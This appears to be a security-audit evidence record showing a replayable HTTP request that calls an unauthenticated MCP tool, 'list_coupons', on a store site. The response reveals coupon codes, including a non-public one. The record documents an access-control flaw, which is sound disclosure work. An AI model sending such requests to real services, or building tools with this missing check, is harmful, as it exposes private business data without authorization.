## Evidence: mcp-coupon-disclosure — Coupon Codes via Unauthenticated MCP Tool

### Request (no Authorization header)
POST /mcp/ HTTP/1.1
Host: duck-store.escape.tech
Accept: application/json, text/event-stream
Content-Type: application/json

{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"list_coupons","arguments":{}}}

### Response
HTTP/1.1 200 OK
Content-Type: text/event-stream

event: message
data: {"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"[{\"id\":1,\"code\":\"WELCOME10\",\"discount_percent\":10.0,\"is_public\":true},{\"id\":2,\"code\":\"DUCKY20\",\"discount_percent\":20.0,\"is_public\":false}]"}]}}

The tool lists coupon codes, including non-public ones, to an unauthenticated caller.
